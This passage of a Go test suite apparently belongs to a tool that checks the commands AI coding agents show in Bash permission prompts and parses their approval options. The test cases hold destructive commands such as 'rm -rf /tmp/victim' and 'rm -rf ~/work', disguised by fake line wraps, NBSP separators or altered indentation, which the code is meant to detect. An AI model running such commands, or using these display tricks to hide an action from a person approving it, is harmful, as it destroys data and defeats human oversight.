		{"a newline on screen, inside a short row", 100, []string{" rm -rf /tmp", " /x"}, "rm -rf /tmp/x", false},
		{"a newline at the pane's edge looks like a wrap", 14, []string{" echo safe", " rm -rf /tmp"}, "echo safe rm -rf /tmp", true},

		{"a space more before the row end", 48, []string{" cd /tmp/x && go test -race -timeout 5m", " ./internal/daemon ./internal/agent"}, strings.Replace(long, " ./internal/daemon", "  ./internal/daemon", 1), true},
		{"a space more after the row end", 48, []string{" cd /tmp/x && go test -race -timeout 5m", "   ./internal/daemon ./internal/agent"}, long, true},

		{"a multi-line command", 100, []string{" echo safe", " rm -rf /tmp/victim"}, "echo safe\nrm -rf /tmp/victim", true},
		{"a newline only in the command", 100, []string{" echo safe rm -rf /tmp/victim"}, "echo safe\nrm -rf /tmp/victim", false},
		{"a newline off screen", 100, []string{" echo safe"}, "rm -rf /tmp/victim\necho safe", false},
		{"a tab off screen", 100, []string{" echo safe", " +3 lines (ctrl+o to see more)"}, "echo safe\tb", false},
	} {
		e := vt.New(tc.cols, 30, nil)
		form := append([]string{" Bash command", "╌╌╌"}, tc.rows...)
		form = append(form, "╌╌╌", " Do you want to proceed?", " ❯ 1. Yes", "   2. No")
		e.Write([]byte(strings.Join(form, "\r\n")))
		if got := CommandShown(model.ProviderClaude, e.Snapshot(), tc.command); got != tc.want {
			t.Errorf("%s: got %v, want %v", tc.name, got, tc.want)
		}
	}
	// A wrapped row is measured in cells: these rows are full, in half as many runes.
	six, eight := strings.Repeat("界", 6), strings.Repeat("界", 8)
	for _, tc := range []struct {
		name, command string
		rows          []string
	}{
		{"cut inside a word", "echo " + strings.Repeat("界", 20) + "/x", []string{" echo " + strings.Repeat("界", 20) + "/x"}},
		{"moved between words", "echo " + six + " " + eight, []string{" echo " + six, " " + eight}},
		{"moved between words with a gutter", "echo " + six + " " + eight, []string{" │ echo " + six, " │ " + eight}},
	} {
		e := vt.New(30, 30, nil)
		e.Write([]byte(strings.Join(append(append([]string{"╌╌╌"}, tc.rows...), "╌╌╌", " Do you want to proceed?", " ❯ 1. Yes", "   2. No"), "\r\n")))
		if !CommandShown(model.ProviderClaude, e.Snapshot(), tc.command) {
			t.Errorf("wide, %s: not shown", tc.name)
		}
	}
	e := vt.New(40, 30, nil)
	e.Write([]byte(strings.Join([]string{"  $ go test -race -timeout 5m ./internal", "    /agent", "", "› 1. Yes, proceed (y)", "  2. No (esc)"}, "\r\n")))
	if !CommandShown(model.ProviderCodex, e.Snapshot(), "go test -race -timeout 5m ./internal/agent") {
		t.Error("codex, wrapped: not shown")
	}
}

// Line breaks and indentation must identify the command from the hook.
func TestCommandLineStructure(t *testing.T) {
	for _, p := range []model.Provider{model.ProviderClaude, model.ProviderCodex} {
		for _, tc := range []struct {
			name, command string
			rows          []string
			want          bool
		}{
			{"split echo", "echo cleanup rm -rf /tmp/work", []string{"echo cleanup", "rm -rf /tmp/work"}, false},
			{"dedented Python", "python3 <<'PY'\nif False:\n    shutil.rmtree('/tmp/work')\nPY", []string{"python3 <<'PY'", "if False:", "shutil.rmtree('/tmp/work')", "PY"}, false},
			{"joined commands", "echo cleanup\nrm -rf /tmp/work", []string{"echo cleanup rm -rf /tmp/work"}, false},
			{"missing tab indent", "if true; then\n\trm -rf /tmp/work\nfi", []string{"if true; then", "rm -rf /tmp/work", "fi"}, false},
			{"NBSP separator", "echo hi\u00a0&& rm -rf /tmp/work", []string{"echo hi && rm -rf /tmp/work"}, false},
			{"same Python indent", "python3 <<'PY'\nif False:\n    shutil.rmtree('/tmp/work')\nPY", []string{"python3 <<'PY'", "if False:", "    shutil.rmtree('/tmp/work')", "PY"}, true},
			{"relative indent", "  echo one\n    echo two\necho three", []string{"  echo one", "    echo two", "echo three"}, true},
			{"blank lines differ", "echo one\n \t\n echo two", []string{"echo one", "", " ", " echo two"}, false},
			{"same blank lines", "echo one\n\n \n echo two", []string{"echo one", "", " ", " echo two"}, true},
			{"different blank counts", "echo one\n\n echo two", []string{"echo one", "", " ", " echo two"}, false},
			{"missing blank line", "echo one\n\necho two", []string{"echo one", "echo two"}, false},
			{"extra blank line", "echo one\necho two", []string{"echo one", "", "echo two"}, false},
			{"blank line after backslash", "echo \\\nrm -rf ~/work", []string{`echo \`, "", "rm -rf ~/work"}, false},
			{"same blank line after backslash", "echo \\\n\nrm -rf ~/work", []string{`echo \`, "", "rm -rf ~/work"}, true},
			{"missing blank line after backslash", "echo \\\n\nrm -rf ~/work", []string{`echo \`, "rm -rf ~/work"}, false},
			{"blank row within wrap", "echo " + strings.Repeat("x", 89) + " rm -rf ~/work", []string{"echo " + strings.Repeat("x", 89), "", "rm -rf ~/work"}, false},
			{"same wrapped line", "echo " + strings.Repeat("x", 89) + " rm -rf ~/work", []string{"echo " + strings.Repeat("x", 89), "rm -rf ~/work"}, true},
			{"blank lines around command", " \n\necho one\n \n", []string{"echo one", "", " "}, true},
			{"tab stop", " echo one\n \techo two", []string{" echo one", "        echo two"}, p == model.ProviderClaude},
			{"tab on first line", "\techo one\n        echo two", []string{"echo one", "echo two"}, p == model.ProviderClaude},
			{"Codex tab between words", "echo\tone", []string{"echo one"}, p == model.ProviderClaude},
		} {
			t.Run(string(p)+"/"+tc.name, func(t *testing.T) {
				rows := []string{" Bash command", "╌╌╌"}
				for i, r := range tc.rows {
					if p == model.ProviderClaude {
						rows = append(rows, " │ "+r)
					} else if i == 0 {
						rows = []string{"  $ " + r}
					} else {
						rows = append(rows, "  "+r)
					}
				}
				if p == model.ProviderClaude {
					rows = append(rows, "╌╌╌", " Do you want to proceed?", " ❯ 1. Yes", "   2. No")
				} else {
					rows = append(rows, "", "› 1. Yes, proceed (y)", "  2. No (esc)")
				}
				if got := CommandShown(p, gridOf(rows...), tc.command); got != tc.want {
					t.Errorf("got %v, want %v", got, tc.want)
				}
			})
		}
	}
}

// Only a Bash permission request carries a command to compare; another request
// says the last command no longer applies, and other events say nothing.
func TestAskedCommand(t *testing.T) {
	for _, tc := range []struct {
		payload string
		command string
		ok      bool
	}{
		{`{"hook_event_name":"PermissionRequest","tool_name":"Bash","tool_input":{"command":"git push"}}`, "git push", true},
		{`{"hook_event_name":"PermissionRequest","tool_name":"Bash","tool_input":{"command":["git","push"]}}`, "", true},
		{`{"hook_event_name":"PermissionRequest","tool_name":"apply_patch","tool_input":{"command":"*** Begin Patch"}}`, "", true},
		{`{"hook_event_name":"PermissionRequest","tool_name":"Edit","tool_input":{"file_path":"a.go"}}`, "", true},
		{`{"hook_event_name":"PermissionRequest","tool_name":"ExitPlanMode","tool_input":{}}`, "", false},
		{`{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"git push"}}`, "", false},
		{`{"hook_event_name":"Notification","notification_type":"permission_prompt"}`, "", false},
		{`{"hook_event_name":"PermissionRequest","transcript_path":null,"tool_name":"Bash","tool_input":{"command":"git push"}}`, "", false},
	} {
		if command, ok := AskedCommand([]byte(tc.payload)); command != tc.command || ok != tc.ok {
			t.Errorf("%s: got %q %v", tc.payload, command, ok)
		}
	}
}

// Allow and Deny answer a menu that lists Yes first. codex-folder-access.txt
// is Codex 0.172's first screen in an untrusted folder; claude-permission-tip.txt
// is Claude Code 2.1.332's permission prompt with its auto mode tip.
func TestAnswersYes(t *testing.T) {
	for file, want := range map[string]bool{
		"claude-permission-tip.txt":     true,
		"claude-permission-warning.txt": true,
		"tuios-codex-approval.txt":      true,
		"codex-folder-access.txt":       false,
		"claude-model-menu.txt":         false,
	} {
		p := model.ProviderClaude
		if strings.Contains(file, "codex") {
			p = model.ProviderCodex
		}
		if got := AnswersYes(p, screenFixture(t, file)); got != want {
			t.Errorf("%s: AnswersYes = %v, want %v", file, got, want)
		}
	}
}

// TestFormUpPopup keeps a composer send from pressing Enter on a popup,
// such as Claude Code's unnumbered auto mode default dialog.
func TestFormUpPopup(t *testing.T) {
	g := screenFixture(t, "popups/synthetic-claude-auto-mode-default.txt")
	if !FormUp(model.ProviderClaude, g, "") {
		t.Fatal("auto mode dialog is not a form")
	}
}

// TestPlanOffersTextField offers no plan button while the cursor is on
// "Tell Claude what to change": its field would take the digit.
func TestPlanOffersTextField(t *testing.T) {
	b, err := os.ReadFile("testdata/claude-plan-feedback.txt")
	if err != nil {
		t.Fatal(err)
	}
	s := strings.Replace(strings.Replace(string(b), "❯ 1. Yes, and use", "  1. Yes, and use", 1), "  3. Tell Claude", "❯ 3. Tell Claude", 1)
	g := gridOf(strings.Split(strings.TrimRight(s, "\n"), "\n")...)
	a := model.Activity{Provider: model.ProviderClaude, State: model.StatePlanReady}
	if StateOf(a.Provider, g) != a.State {
		t.Fatalf("state %q", StateOf(a.Provider, g))
	}
	if got := Offers(a, g); len(got) != 0 {
		t.Fatalf("offers %v with the cursor on the text field", got)
	}
}

func TestApprovalOptions(t *testing.T) {
	for _, tc := range []struct {
		p                  model.Provider
		file, kinds, label string
	}{
		{model.ProviderAntigravity, "popups/agy-tool-confirm-url-access", "allow allow-session allow-always deny deny-session deny-always", "No, and always deny access to 'apple.com' (Persist to settings.json)"},
		{model.ProviderAntigravity, "popups/agy-tool-confirm-command", "allow allow-session allow-always deny", "Yes, and always allow for commands that start with 'echo' (Persist to settings.json)"},
		{model.ProviderAntigravity, "popups/agy-tool-confirm-file-access", "allow allow-always deny", "Yes, and always allow non-workspace access"},
		{model.ProviderClaude, "popups/claude-perm-bash-prefix", "allow allow-always allow-session deny", "No"},
		{model.ProviderCodex, "tuios-codex-approval", "allow allow-always deny", "Yes, and don't ask again for this command"},
	} {
		g := popupGrid(t, "testdata/"+tc.file+".txt")
		got := ApprovalOptions(tc.p, g)
		var kinds []string
		found := false
		for i, o := range got {
			kinds = append(kinds, o.Kind)
			found = found || o.Label == tc.label
			if o.ID != strconv.Itoa(i+1) {
				t.Error(o)
			}
		}
		if strings.Join(kinds, " ") != tc.kinds || !found {
			t.Errorf("%s (%v): %+v", tc.file, StateOf(tc.p, g), got)
		}
	}
}

// A label Codex wraps after a URL's slashes joins without a space there.
func TestApprovalOptionsWrappedURL(t *testing.T) {
	g := gridOf("  Would you like to run the following command?", "", "  $ curl -sI https://example.com", "",
		"› 1. Yes, proceed (y)", "  2. Yes, and don't ask again for commands that start with `curl -sI https://", "     example.com` (p)",
		"  3. No, and tell Codex what to do differently (esc)", "", "  Press enter to confirm or esc to cancel")
	opts := ApprovalOptions(model.ProviderCodex, g)
	if len(opts) != 3 || opts[1].Label != "Yes, and don't ask again for commands that start with `curl -sI https://example.com`" {
		t.Fatalf("options %+v", opts)
	}
}

// With the cursor on an amend or tell-the-agent field, a digit types into
// the field, so the prompt lists no options to press.
func TestApprovalOptionsTextField(t *testing.T) {
	for _, tc := range []struct {
		p    model.Provider
		file string
	}{
		{model.ProviderAntigravity, "popups/agy-tool-confirm-amend"},
		{model.ProviderClaude, "popups/claude-perm-edit-amend"},
	} {
		g := popupGrid(t, "testdata/"+tc.file+".txt")
		if StateOf(tc.p, g) != model.StatePendingApproval {
			t.Fatalf("%s: state %v", tc.file, StateOf(tc.p, g))
		}
		if got := ApprovalOptions(tc.p, g); got != nil {
			t.Errorf("%s: options %+v with the cursor on a text field", tc.file, got)
		}
	}
}

// A Claude label wrapped after a path keeps its space, and Claude's key
// hint goes as Codex's does.
func TestApprovalOptionsClaudeLabels(t *testing.T) {
	g := gridOf(" Bash command", " ls src/", "", " Do you want to proceed?", " ❯ 1. Yes",
		"   2. Yes, and allow reading from src/", "      during this session (shift+tab)", "   3. No", "", " Esc to cancel")
	opts := ApprovalOptions(model.ProviderClaude, g)
	if len(opts) != 3 || opts[1].Label != "Yes, and allow reading from src/ during this session" {
		t.Fatalf("options %+v", opts)
	}
}
